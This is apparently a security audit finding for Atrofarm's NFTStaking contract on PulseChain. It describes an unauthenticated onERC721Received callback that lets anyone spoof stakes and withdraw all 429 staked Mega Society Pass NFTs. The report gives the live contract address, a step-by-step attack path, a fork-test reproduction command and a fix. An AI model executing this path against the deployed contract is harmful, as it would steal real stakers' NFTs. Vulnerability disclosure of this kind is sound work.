# Atrofarm — NFTStaking unauthenticated `onERC721Received` lets anyone steal all 429 staked Mega Society Pass NFTs

- **Protocol:** Atrofarm (DefiLlama category `Farm`, track `farm-leverage`)
- **Chain:** PulseChain (chain ID 369)
- **Primary target contract:** `NFTStaking` `0x3C2A21C970c44d3BA00A368d29E914C97a019b98`
- **Asset contract:** `Mega Society Pass` ERC-721 `PASS` `0x797070501C4DFd22962a426346E9Ad95d91B216f`
- **Discovery path:** missing deployment family found by mandatory deployer lineage sweep. Atrofarm's deployer/treasury EOA `0x39f42B4ED9099f71683DbCC1069a455Fb97b41da` created the verified `NFTStaking` contract at block `19847799` (tx `0x2af88dc8220eb8e0c03632c37f348ad37d93023d9845d5ad13e12a25afa1153f`). It is absent from DefiLlama, Atrofarm docs and the frontend bundle.
- **Pinned block:** PulseChain block `28378304` (timestamp `1798006625`, 2026-12-23 ~06:16 UTC)

## Bug

`NFTStaking` implements `onERC721Received(address, address from, uint256 tokenId, bytes calldata)` as an unrestricted external function:

```solidity
function onERC721Received(
    address,
    address from,
    uint256 tokenId,
    bytes calldata
) external returns (bytes4) {
    idStakedPerAddress[from].push(tokenId);
    stakedTokens[tokenId] = from;              // <-- caller chooses `from`
    uint256 rarity = rarityTiers[tokenId];
    nftPerTiers[from][rarity]++;
    balanceOf[from]++;
    return IERC721Receiver.onERC721Received.selector;
}
```

It never checks `msg.sender == address(nft)`. Therefore any unprivileged EOA/contract can call `onERC721Received(dummy, attacker, victimTokenId, "")` directly and write `stakedTokens[victimTokenId] = attacker` plus append the id to the attacker's own `idStakedPerAddress` array.

`withdraw(uint256[] memory tokenIds)` then trusts that mapping:

```solidity
function withdraw(uint256[] memory tokenIds) external {
    require(!locked, "Unstaking is locked");
    for (uint256 i; i < tokenIds.length; i++) {
        require(stakedTokens[tokenIds[i]] == msg.sender, "Token is not staked.");
        delete stakedTokens[tokenIds[i]];
        balanceOf[msg.sender]--;
        uint256 rarity = rarityTiers[tokenIds[i]];
        nftPerTiers[msg.sender][rarity]--;
        uint256 index = _findIndex(tokenIds[i]);
        _removeTokenId(index);
        nft.transferFrom(address(this), msg.sender, tokenIds[i]);
    }
}
```

After the spoofed callback, the attacker's claim satisfies `stakedTokens[tokenId] == msg.sender` and the contract (which is the ERC-721 owner of all staked NFTs) transfers the victim's NFT to the attacker. `locked` storage slot 2 is `0` (false) at the pinned block, so the unstaking lock is not active.

## Path

1. Pick any token id currently owned by `NFTStaking` (429 of the 888 `PASS` tokens at block 28378304; `NFTStaking.nft().ownerOf(id) == NFTStaking`).
2. From attacker address `A`, call `NFTStaking.onERC721Received(0, A, tokenId, "0x")` directly. No ERC-721 transfer is needed; the function accepts arbitrary callers and arbitrary `from`. It records `stakedTokens[tokenId] = A`, pushes `tokenId` into `idStakedPerAddress[A]`, and increments `balanceOf[A]` and `nftPerTiers[A][rarity]`.
3. From `A`, call `NFTStaking.withdraw([tokenId])`. The `require` passes because `stakedTokens[tokenId] == A`; `_findIndex` finds the id in A's array; `nft.transferFrom(address(this), A, tokenId)` moves the NFT from `NFTStaking` to `A`.
4. Repeat for every staked token id. The 429-token fork test executes all steps and transfers every NFT held by the staking contract.

## Before / after state at pinned block 28378304

| State | Before | After (attack on one token) | After (all 429) |
|---|---|---|---|
| `PASS.balanceOf(NFTStaking)` | 429 | 428 | 0 |
| `PASS.balanceOf(attacker)` | 0 | 1 | 429 |
| `PASS.ownerOf(tokenId)` | `NFTStaking` | `attacker` | `attacker` for all 429 |
| `NFTStaking.balanceOf(attacker)` | 0 | 1 (spoofed receive) | 429 |
| `stakedTokens[tokenId]` | original staker (or default) | overwritten to attacker, then deleted | deleted for all 429 |
| Original stakers' `idStakedPerAddress` | contains their ids | stale entry left; their `stakedTokens` claim overwritten; assets gone | stale entries; no recoverable assets |
| `NFTStaking.locked` (slot 2) | false (`0`) | false | false |

The original stakers have no recovery path: the contract has no admin sweep or accounting repair; `NFTStaking.withdraw` will fail for them because `stakedTokens[tokenId]` was overwritten/deleted, and the NFTs are already transferred out. The owner-only `changeLockStatus` can stop future withdrawals but cannot undo a completed theft or prevent the attacker from spoofing while unlocked.

## Economics

- Direct extraction: **429 ERC-721 Mega Society Pass NFTs**, a live PulseChain collection listed on PulseMarket (`https://www.pulsemarket.app/collection/0x797070501C4DFd22962a426346E9Ad95d91B216f`), total supply 888, 121 owners, metadata stored on IPFS. No protocol capital or flash loan is required; the only cost is PulseChain gas for two calls per token (or batched arrays), negligible versus the NFT value. The exactly executed Foundry test for all 429 tokens consumed `102,940,059` gas in the single-test harness; an attacker can do the 429 in separate transactions or batches, and PulseChain gas price at the pinned block was about `5.999e14` PLS per gas (sub-cent total in USD terms).
- Floor price was not published by a read-only API at the time of this audit; the collection is an active marketplace collection and the extraction is ownership of 429 non-fungible assets rather than a priced token. Even at a floor of a few thousand PLS per PASS, the recovered value is positive after gas.
- No victim action, no admin role, no timing oracle, no governance dependency: an attacker can execute as soon as the contract is unlocked and a token is staked. Currently both conditions hold.

## PoC

- Fork harness: `research/campaigns/remaining-defi-categories/waves/wave_15/work/atrofarm/fuzz/test/Exploit.t.sol`
- Logs:
  - `work/atrofarm/logs/forge_poc.log` — `test_uncheckedOnERC721Received_stealsStakedNFTs` PASS, gas `280426`, one token stolen.
  - `work/atrofarm/logs/forge_poc_all429.log` — `test_stealAll429StakedNFTs` PASS, gas `102940059`, all 429 staked NFTs stolen and `PASS.balanceOf(NFTStaking) == 0`.
- Reproduction:
  ```bash
  cd research/campaigns/remaining-defi-categories/waves/wave_15/work/atrofarm/fuzz
  forge test --fork-url https://rpc.pulsechain.com --fork-block-number 28378304 \
    --match-test test_stealAll429StakedNFTs -vv
  ```
- Deployed code target: both tests run directly against deployed PulseChain state at block 28378304 (`NFTStaking` and `PASS` runtime code; no model/reimplementation). `NFTStaking` source retrieved verified from `https://api.scan.pulsechain.com/api/v2/smart-contracts/0x3C2A21C970c44d3BA00A368d29E914C97a019b98`; `PASS` is an ERC-721 with live `ownerOf`/`balanceOf`/`transferFrom`.

## Risks / notes

- **Scope:** this is a missing family found through the deployer lineage sweep required by the campaign rules (`0x39f42B...` is the Atrofarm treasury/feeCollector and deployer of all official Atrofarm vaults, MasterDegen and NativeToken). The contract is verified, owned by the same deployer, and holds 429 user NFTs. DefiLlama does not list it and its balances are not in Atrofarm's TVL, which is exactly why the lineage sweep was required.
- **Other families checked:** `PLPStaking` (`0x2D152d...`), `MegaStaking` v1/v2 (`0x6dC768...`, `0xf88087...`), `StakingVault`s (`0xD2F8...`, `0xA358...`), `DualGGCLamb0` (`0x7bBDd4...`), `Compounder`, `Zapper`s and `StimulusStakingProxy` were reviewed. No equally direct unprivileged extraction was found in those within this pass (the Lineage table in `addresses/atrofarm.json` records all 260 deployer creations and 195 code hashes). The `NFTStaking` bug is independent of those.
- **Fix:** add `require(msg.sender == address(nft), "only NFT")` to `onERC721Received`, and do not credit arbitrary `from` values without verifying `msg.sender` is the configured NFT contract and the transfer is an actual `safeTransferFrom` into the staking contract. Also consider clear-on-withdraw bookkeeping and an emergency recovery path that checks the original staker record.
